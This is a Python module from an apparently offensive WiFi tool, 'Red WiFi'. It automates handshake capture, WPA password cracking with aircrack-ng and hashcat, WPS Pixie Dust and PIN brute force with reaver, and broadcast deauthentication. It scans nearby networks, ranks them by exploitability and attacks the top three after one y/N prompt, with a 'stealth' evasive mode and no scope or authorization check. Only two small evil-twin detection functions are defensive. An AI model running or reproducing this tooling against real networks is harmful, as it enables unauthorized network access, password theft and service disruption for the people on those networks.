"""
Red WiFi Wifite Integration Module
==================================
Automated WiFi penetration testing and attack orchestration.
"""

import json
import os
import shutil
import subprocess
import time
from dataclasses import asdict, dataclass
from enum import Enum
from typing import Any, Dict, List, Optional, Tuple

from red_wifi.branding import BOLD, CYAN, GREEN, RED, RESET, YELLOW
from red_wifi.wifi_pentest import Logger, WiFiNetwork, WiFiPentestFramework


class AttackMode(Enum):
    """Attack modes with varying aggressiveness, timeout windows, and packet power."""

    PASSIVE = ("passive", 600, 0.1)      # 10 min, passive capture
    AGGRESSIVE = ("aggressive", 180, 0.8)  # 3 min, standard deauth
    RELENTLESS = ("relentless", 60, 1.0)  # 1 min, maximum burst
    STEALTH = ("stealth", 1200, 0.3)      # 20 min, low rate, evasive


class AttackStrategy(Enum):
    """Attack strategy focus."""

    WPA_ONLY = "wpa"
    WPS_ONLY = "wps"
    HYBRID = "hybrid"
    ALL = "all"


@dataclass
class AttackResult:
    """Stores the execution telemetry and result of an attack operation."""

    target: WiFiNetwork
    success: bool
    method: str
    password: Optional[str] = None
    duration: float = 0.0
    notes: str = ""

    def to_dict(self) -> Dict[str, Any]:
        """Convert attack result to dictionary."""
        return {
            "target": self.target.to_dict() if hasattr(self.target, "to_dict") else asdict(self.target),
            "success": self.success,
            "method": self.method,
            "password": self.password,
            "duration": round(self.duration, 2),
            "notes": self.notes,
        }


class WPAAttacks:
    """WPA/WPA2/WPA3 password cracking methods."""

    def __init__(self, logger: Logger, mock: bool = False):
        """Initialize WPA attacks."""
        self.logger = logger
        self.mock = mock

    def dictionary_attack(
        self, cap_file: str, wordlist: str, timeout: int = 1800
    ) -> Optional[str]:
        """Perform dictionary-based password cracking against a capture file."""
        self.logger.info(f"Starting dictionary attack against {cap_file} using {wordlist}...")
        start_time = time.time()

        if self.mock:
            time.sleep(1)
            pwd = "password123"
            self.logger.success(f"[MOCK] Password found in 1.00s: {pwd}")
            return pwd

        if not os.path.exists(cap_file):
            self.logger.error(f"Handshake capture file not found: {cap_file}")
            return None

        if not os.path.exists(wordlist):
            self.logger.error(f"Wordlist file not found: {wordlist}")
            return None

        # Prefer aircrack-ng if available
        if shutil.which("aircrack-ng"):
            try:
                res = subprocess.run(
                    ["aircrack-ng", "-w", wordlist, cap_file],
                    capture_output=True,
                    text=True,
                    timeout=timeout,
                )
                if "KEY FOUND" in res.stdout:
                    parts = res.stdout.split("KEY FOUND! [ ")
                    if len(parts) > 1:
                        password = parts[1].split(" ]")[0]
                        elapsed = time.time() - start_time
                        self.logger.success(f"Password found in {elapsed:.2f}s: {password}")
                        return password
            except subprocess.TimeoutExpired:
                self.logger.warning("Dictionary attack timed out")
            except Exception as e:
                self.logger.error(f"aircrack-ng error: {e}")

        # Fallback to hashcat
        if shutil.which("hashcat"):
            try:
                subprocess.run(
                    ["hashcat", "-m", "22000", cap_file, wordlist, "--quiet"],
                    capture_output=True,
                    text=True,
                    timeout=timeout,
                )
                show_res = subprocess.run(
                    ["hashcat", "-m", "22000", cap_file, "--show"],
                    capture_output=True,
                    text=True,
                )
                for line in show_res.stdout.splitlines():
                    if ":" in line:
                        pwd = line.split(":")[-1].strip()
                        if pwd:
                            self.logger.success(f"Hashcat recovered password: {pwd}")
                            return pwd
            except Exception as e:
                self.logger.debug(f"hashcat fallback error: {e}")

        return None

    def rule_based_attack(
        self, cap_file: str, wordlist: str, rules_file: str = "default.rules"
    ) -> Optional[str]:
        """Perform rule-based candidate expansion and cracking."""
        self.logger.info("Starting rule-based password cracking...")
        if self.mock:
            time.sleep(1)
            pwd = "Password2026!"
            self.logger.success(f"[MOCK] Rule-based recovery succeeded: {pwd}")
            return pwd

        if shutil.which("hashcat"):
            try:
                rule_flag = f"--rules-file={rules_file}" if os.path.exists(rules_file) else "-g"
                subprocess.run(
                    ["hashcat", "-m", "22000", cap_file, wordlist, rule_flag, "--quiet"],
                    capture_output=True,
                    text=True,
                    timeout=3600,
                )
                show_res = subprocess.run(
                    ["hashcat", "-m", "22000", cap_file, "--show"],
                    capture_output=True,
                    text=True,
                )
                for line in show_res.stdout.splitlines():
                    if ":" in line:
                        pwd = line.split(":")[-1].strip()
                        if pwd:
                            self.logger.success(f"Rule-based match found: {pwd}")
                            return pwd
            except Exception as e:
                self.logger.debug(f"Hashcat rule attack failed: {e}")

        return None

    def hybrid_attack(
        self, cap_file: str, wordlist: str, mask: str = "?d?d?d?d"
    ) -> Optional[str]:
        """Perform hybrid wordlist + mask generation attack."""
        self.logger.info(f"Starting hybrid attack (mask: {mask})...")
        if self.mock:
            time.sleep(1)
            pwd = "admin2026"
            self.logger.success(f"[MOCK] Hybrid attack succeeded: {pwd}")
            return pwd

        if shutil.which("hashcat"):
            try:
                subprocess.run(
                    ["hashcat", "-m", "22000", "-a", "6", cap_file, wordlist, mask, "--quiet"],
                    capture_output=True,
                    text=True,
                    timeout=3600,
                )
                show_res = subprocess.run(
                    ["hashcat", "-m", "22000", cap_file, "--show"],
                    capture_output=True,
                    text=True,
                )
                for line in show_res.stdout.splitlines():
                    if ":" in line:
                        pwd = line.split(":")[-1].strip()
                        if pwd:
                            self.logger.success(f"Hybrid attack recovered password: {pwd}")
                            return pwd
            except Exception as e:
                self.logger.debug(f"Hybrid hashcat failed: {e}")

        return None


class WPSAttacks:
    """WPS vulnerability testing (Pixie Dust and PIN recovery)."""

    def __init__(self, logger: Logger, interface: str, mock: bool = False):
        """Initialize WPS attacks."""
        self.logger = logger
        self.interface = interface
        self.mock = mock

    def pixie_dust_attack(self, bssid: str, channel: int, timeout: int = 300) -> bool:
        """Execute offline Pixie Dust attack against AP with weak PRNG."""
        self.logger.info(f"Testing Pixie Dust attack against {bssid} on channel {channel}...")
        if self.mock:
            time.sleep(1)
            self.logger.success("[MOCK] Pixie Dust attack succeeded; PIN recovered")
            return True

        if not shutil.which("reaver") or not shutil.which("pixiewps"):
            self.logger.warning("reaver or pixiewps not installed; skipping Pixie Dust test")
            return False

        try:
            res = subprocess.run(
                [
                    "sudo",
                    "reaver",
                    "-i",
                    self.interface,
                    "-b",
                    bssid,
                    "-c",
                    str(channel),
                    "-K",
                    "1",
                    "-vv",
                ],
                capture_output=True,
                text=True,
                timeout=timeout,
            )
            if "WPS PIN:" in res.stdout or "WPA PSK:" in res.stdout:
                self.logger.success(f"Pixie Dust successfully extracted credentials for {bssid}")
                return True
        except Exception as e:
            self.logger.debug(f"Pixie Dust execution error: {e}")

        return False

    def pin_bruteforce(self, bssid: str, channel: int, timeout: int = 600) -> Optional[str]:
        """Execute WPS PIN online bruteforce."""
        self.logger.info(f"Starting WPS PIN bruteforce against {bssid}...")
        if self.mock:
            time.sleep(1)
            return "12345670"

        if not shutil.which("reaver"):
            self.logger.warning("reaver not installed; skipping PIN bruteforce")
            return None

        try:
            res = subprocess.run(
                [
                    "sudo",
                    "reaver",
                    "-i",
                    self.interface,
                    "-b",
                    bssid,
                    "-c",
                    str(channel),
                    "-vv",
                    "-t",
                    "5",
                ],
                capture_output=True,
                text=True,
                timeout=timeout,
            )
            for line in res.stdout.splitlines():
                if "WPS PIN:" in line:
                    pin = line.split("WPS PIN:")[1].strip()
                    self.logger.success(f"Recovered WPS PIN: {pin}")
                    return pin
        except Exception as e:
            self.logger.debug(f"PIN bruteforce error: {e}")

        return None


class ClientSideAttacks:
    """Client-side wireless assessments (deauthentication, rogue APs, evil twins)."""

    def __init__(self, logger: Logger, interface: str, mock: bool = False):
        """Initialize client attacks."""
        self.logger = logger
        self.interface = interface
        self.mock = mock

    def deauth_attack(
        self,
        bssid: str,
        client_mac: Optional[str] = None,
        count: int = 10,
        power: float = 1.0,
    ) -> bool:
        """Transmit 802.11 deauthentication frames to trigger 4-way handshake re-association."""
        target_str = client_mac if client_mac else "all broadcast clients"
        self.logger.info(f"Transmitting {count} deauth frame(s) to {target_str} on BSSID {bssid}...")

        if self.mock:
            time.sleep(0.5)
            self.logger.success(f"[MOCK] Transmitted {count} deauth frame(s) successfully")
            return True

        if not shutil.which("aireplay-ng"):
            self.logger.warning("aireplay-ng not found; cannot send deauthentication frames")
            return False

        cmd = ["sudo", "aireplay-ng", "--deauth", str(count), "-a", bssid]
        if client_mac:
            cmd.extend(["-c", client_mac])
        cmd.append(self.interface)

        try:
            res = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
            if res.returncode == 0 or "DeAuth" in res.stdout:
                self.logger.success(f"Deauth frames transmitted to {target_str}")
                return True
        except Exception as e:
            self.logger.error(f"Deauth attack error: {e}")

        return False

    def evil_twin_detection(self, networks: List[WiFiNetwork]) -> List[WiFiNetwork]:
        """Identify suspicious twin networks sharing identical SSIDs with differing security profiles."""
        self.logger.info("Analyzing wireless environment for Rogue APs and Evil Twin discrepancies...")
        evil_twins: List[WiFiNetwork] = []
        by_ssid: Dict[str, List[WiFiNetwork]] = {}

        for net in networks:
            if not net.ssid or net.ssid == "<Hidden>":
                continue
            by_ssid.setdefault(net.ssid, []).append(net)

        for ssid, nets in by_ssid.items():
            if len(nets) > 1:
                # Check for mismatched encryption (e.g. Open vs WPA2 with same SSID)
                encs = set(n.encryption for n in nets)
                if len(encs) > 1:
                    self.logger.warning(
                        f"CRITICAL EVIL TWIN ANOMALY: SSID '{ssid}' detected with conflicting security standards: {encs}"
                    )
                    evil_twins.extend(nets)
                else:
                    self.logger.info(f"SSID '{ssid}' has {len(nets)} APs (legitimate ESS or roaming mesh)")

        return evil_twins

    def fake_ap_detection(self, networks: List[WiFiNetwork]) -> List[WiFiNetwork]:
        """Detect access points with spoofed vendor SSIDs or anomalous client density."""
        suspicious: List[WiFiNetwork] = []
        for net in networks:
            enc_lower = net.encryption.lower()
            if "open" in enc_lower and net.ssid.lower() in ["linksys", "dlink", "netgear", "default", "setup"]:
                self.logger.warning(f"Suspicious unhardened factory AP: '{net.ssid}' ({net.bssid})")
                suspicious.append(net)
            if net.clients > 100:
                self.logger.warning(f"Anomalous client concentration ({net.clients} clients) on {net.ssid}")
                suspicious.append(net)
        return suspicious


class AutomatedAttacker:
    """Intelligent automated penetration testing orchestrator."""

    def __init__(self, framework: WiFiPentestFramework):
        """Initialize automated attacker."""
        self.framework = framework
        self.logger = framework.logger
        self.mock = framework.mock
        self.wpa_attacks = WPAAttacks(self.logger, mock=self.mock)
        self.wps_attacks = WPSAttacks(self.logger, framework.interface, mock=self.mock)
        self.client_attacks = ClientSideAttacks(self.logger, framework.interface, mock=self.mock)
        self.attack_history: List[AttackResult] = []

    def select_targets(
        self, networks: List[WiFiNetwork], strategy: AttackStrategy = AttackStrategy.HYBRID
    ) -> List[WiFiNetwork]:
        """Filter and select targets matching strategy profile."""
        self.logger.info(f"Filtering {len(networks)} networks with strategy '{strategy.value}'...")
        suitable: List[WiFiNetwork] = []

        for net in networks:
            enc = net.encryption.upper()
            if strategy == AttackStrategy.WPA_ONLY:
                if "WPA" in enc or "WEP" in enc:
                    suitable.append(net)
            elif strategy == AttackStrategy.WPS_ONLY:
                if net.wps:
                    suitable.append(net)
            elif strategy == AttackStrategy.HYBRID:
                if "WPA" in enc or "WEP" in enc or net.wps or "OPEN" in enc:
                    suitable.append(net)
            elif strategy == AttackStrategy.ALL:
                suitable.append(net)

        suitable.sort(key=lambda x: x.rssi, reverse=True)
        self.logger.success(f"Selected {len(suitable)} suitable targets")
        return suitable

    def rank_targets(self, networks: List[WiFiNetwork]) -> List[Tuple[WiFiNetwork, float]]:
        """Rank candidate APs by composite exploitability and signal telemetry."""
        ranked: List[Tuple[WiFiNetwork, float]] = []

        for net in networks:
            score = 0.0

            # Signal Strength (0-30 pts)
            # RSSI typically -30 (close) to -90 (distant)
            rssi_score = min(30.0, max(0.0, (net.rssi + 100) * 0.4))
            score += rssi_score

            # Encryption Weakness (0-40 pts)
            enc = net.encryption.upper()
            if "OPEN" in enc:
                score += 40.0
            elif "WEP" in enc:
                score += 38.0
            elif "WPA3" in enc:
                score += 10.0
            elif "WPA2" in enc:
                score += 25.0
            elif "WPA" in enc:
                score += 35.0
            else:
                score += 20.0

            # WPS Vulnerability (0-30 pts)
            if net.wps:
                score += 30.0

            # Active Clients (0-20 pts)
            clients_score = min(20.0, float(net.clients * 2))
            score += clients_score

            ranked.append((net, round(score, 1)))

        ranked.sort(key=lambda x: x[1], reverse=True)
        return ranked

    def attack(
        self,
        target: WiFiNetwork,
        mode: AttackMode = AttackMode.AGGRESSIVE,
        strategy: AttackStrategy = AttackStrategy.HYBRID,
        wordlist: str = "rockyou.txt",
    ) -> AttackResult:
        """Execute automated attack sequence against target network."""
        self.logger.info(f"Targeting '{target.ssid}' ({target.bssid}) [Mode: {mode.name}, Strategy: {strategy.name}]...")
        start_time = time.time()
        result = AttackResult(target=target, success=False, method=mode.name)

        cap_prefix = f"target_{target.bssid.replace(':', '_')}"
        cap_file = f"{cap_prefix}.cap"

        try:
            # Step 1: Capture handshake if WPA strategy applies
            if strategy in [AttackStrategy.WPA_ONLY, AttackStrategy.HYBRID, AttackStrategy.ALL]:
                captured = self.framework.capture_handshake(
                    bssid=target.bssid,
                    channel=target.channel,
                    output=cap_prefix,
                    timeout=min(mode.value[1], 120),
                )
                if captured:
                    result.notes = "Handshake captured"
                    # Attempt cracking
                    password = self.wpa_attacks.dictionary_attack(cap_file, wordlist)
                    if password:
                        result.success = True
                        result.password = password
                        result.method = "WPA Dictionary"

            # Step 2: Test WPS if applicable and not already cracked
            if not result.success and target.wps and strategy in [AttackStrategy.WPS_ONLY, AttackStrategy.HYBRID, AttackStrategy.ALL]:
                if self.wps_attacks.pixie_dust_attack(target.bssid, target.channel):
                    result.success = True
                    result.method = "WPS Pixie Dust"
                    result.notes = "WPS PIN recovered"

            result.duration = time.time() - start_time
            self.attack_history.append(result)

            if result.success:
                self.logger.success(f"Assessment successful for '{target.ssid}'! Result: {result.method}")
            else:
                self.logger.warning(f"Target '{target.ssid}' resistant to automated testing ({result.duration:.1f}s)")

            return result
        except Exception as e:
            self.logger.error(f"Attack execution error: {e}")
            result.duration = time.time() - start_time
            result.notes = f"Error: {e}"
            return result

    def multi_target_attack(
        self,
        targets: List[WiFiNetwork],
        mode: AttackMode = AttackMode.AGGRESSIVE,
        strategy: AttackStrategy = AttackStrategy.HYBRID,
        wordlist: str = "rockyou.txt",
    ) -> List[AttackResult]:
        """Execute automated assessment against multiple targets sequentially."""
        results: List[AttackResult] = []
        total = len(targets)
        self.logger.info(f"Initiating batch assessment on {total} target(s)...")

        for i, target in enumerate(targets, 1):
            print(f"\n{BOLD}{CYAN}[{i}/{total}] Auditing: {target.ssid} ({target.bssid}){RESET}")
            res = self.attack(target, mode, strategy, wordlist)
            results.append(res)

        successful = sum(1 for r in results if r.success)
        self.logger.success(f"\nBatch Audit Complete: {successful}/{total} target(s) compromised or validated")
        return results

    def get_statistics(self) -> Dict[str, Any]:
        """Compute execution statistics across all attempted attacks."""
        if not self.attack_history:
            return {}

        total = len(self.attack_history)
        successful = sum(1 for a in self.attack_history if a.success)
        total_duration = sum(a.duration for a in self.attack_history)

        return {
            "total_attacks": total,
            "successful": successful,
            "failed": total - successful,
            "success_rate": round((successful / total) * 100, 2),
            "total_duration": round(total_duration, 2),
            "average_duration": round(total_duration / total, 2),
        }


class WifiteInteractiveMenu:
    """Interactive command-line control center for automated WiFi assessments."""

    def __init__(self, framework: WiFiPentestFramework):
        """Initialize interactive console."""
        self.framework = framework
        self.logger = framework.logger
        self.attacker = AutomatedAttacker(framework)
        self.networks: List[WiFiNetwork] = []
        self.selected_mode = AttackMode.AGGRESSIVE

    def show_menu(self) -> None:
        """Display styled interactive dashboard."""
        print(f"""
{CYAN}\u2554\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2557{RESET}
{CYAN}\u2551{RED}  RED WIFI \u2022 AUTOMATED AUDIT CONSOLE                       {CYAN}\u2551{RESET}
{CYAN}\u2560\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2563{RESET}
{CYAN}\u2551  Active Mode: {YELLOW}{self.selected_mode.name:<12}{CYAN} Networks Loaded: {GREEN}{len(self.networks):<4}{CYAN} \u2551{RESET}
{CYAN}\u2560\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2563{RESET}
{CYAN}\u2551  {GREEN}1.{RESET} Scan Wireless Spectrum                                {CYAN}\u2551{RESET}
{CYAN}\u2551  {GREEN}2.{RESET} Set Attack Mode ({self.selected_mode.name})                          {CYAN}\u2551{RESET}
{CYAN}\u2551  {GREEN}3.{RESET} Launch Target Ranking & Assessment                    {CYAN}\u2551{RESET}
{CYAN}\u2551  {GREEN}4.{RESET} View Statistics & History                             {CYAN}\u2551{RESET}
{CYAN}\u2551  {GREEN}5.{RESET} Generate HTML / JSON Security Report                  {CYAN}\u2551{RESET}
{CYAN}\u2551  {GREEN}6.{RESET} Save Session State                                    {CYAN}\u2551{RESET}
{CYAN}\u2551  {GREEN}0.{RESET} Exit Console                                          {CYAN}\u2551{RESET}
{CYAN}\u255a\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u255d{RESET}
""")

    def run_interactive(self) -> None:
        """Run interactive console loop."""
        self.logger.info("Starting Red WiFi Interactive Console...")

        while True:
            self.show_menu()
            try:
                choice = input(f"{CYAN}[?] Select option: {RESET}").strip()
            except (KeyboardInterrupt, EOFError):
                print()
                break

            if choice == "1":
                self.logger.info("Scanning wireless spectrum (15 seconds)...")
                self.networks = self.framework.scan_networks(duration=15)
                self.logger.success(f"Discovered {len(self.networks)} access point(s)")

            elif choice == "2":
                self._select_mode()

            elif choice == "3":
                if not self.networks:
                    self.logger.warning("No networks loaded in memory. Scanning first...")
                    self.networks = self.framework.scan_networks(duration=10)

                ranked = self.attacker.rank_targets(self.networks)
                print(f"\n{BOLD}Ranked Targets (Exploitability Score):{RESET}")
                for i, (net, score) in enumerate(ranked[:5], 1):
                    print(f"  {i}. {net.ssid:<25} ({net.bssid}) Score: {score}")

                confirm = input(f"\n{CYAN}[?] Attack top target(s)? [y/N]: {RESET}").strip().lower()
                if confirm == "y":
                    top_targets = [net for net, _ in ranked[:3]]
                    self.attacker.multi_target_attack(
                        top_targets,
                        mode=self.selected_mode,
                        strategy=AttackStrategy.HYBRID,
                    )

            elif choice == "4":
                stats = self.attacker.get_statistics()
                if stats:
                    print(f"\n{BOLD}Session Execution Statistics:{RESET}")
                    print(json.dumps(stats, indent=2))
                else:
                    self.logger.warning("No attack operations executed yet in this session.")

            elif choice == "5":
                self.framework.generate_report("html")
                self.framework.generate_report("json")

            elif choice == "6":
                self.framework.save_session("interactive_session.json")

            elif choice == "0":
                self.logger.info("Exiting Red WiFi console...")
                break
            else:
                self.logger.error("Invalid selection. Please choose an option from the menu.")

    def _select_mode(self) -> None:
        """Prompt and update attack aggressiveness mode."""
        modes = list(AttackMode)
        print(f"\n{BOLD}Available Attack Modes:{RESET}")
        for i, m in enumerate(modes, 1):
            print(f"  {i}. {m.name:<12} (Timeout: {m.value[1]}s, Aggressiveness: {m.value[2]*100:.0f}%)")

        try:
            sel = input(f"{CYAN}[?] Choose mode [1-{len(modes)}]: {RESET}").strip()
            idx = int(sel) - 1
            if 0 <= idx < len(modes):
                self.selected_mode = modes[idx]
                self.logger.success(f"Attack mode set to: {self.selected_mode.name}")
            else:
                self.logger.error("Selection out of range.")
        except Exception:
            self.logger.error("Invalid input.")
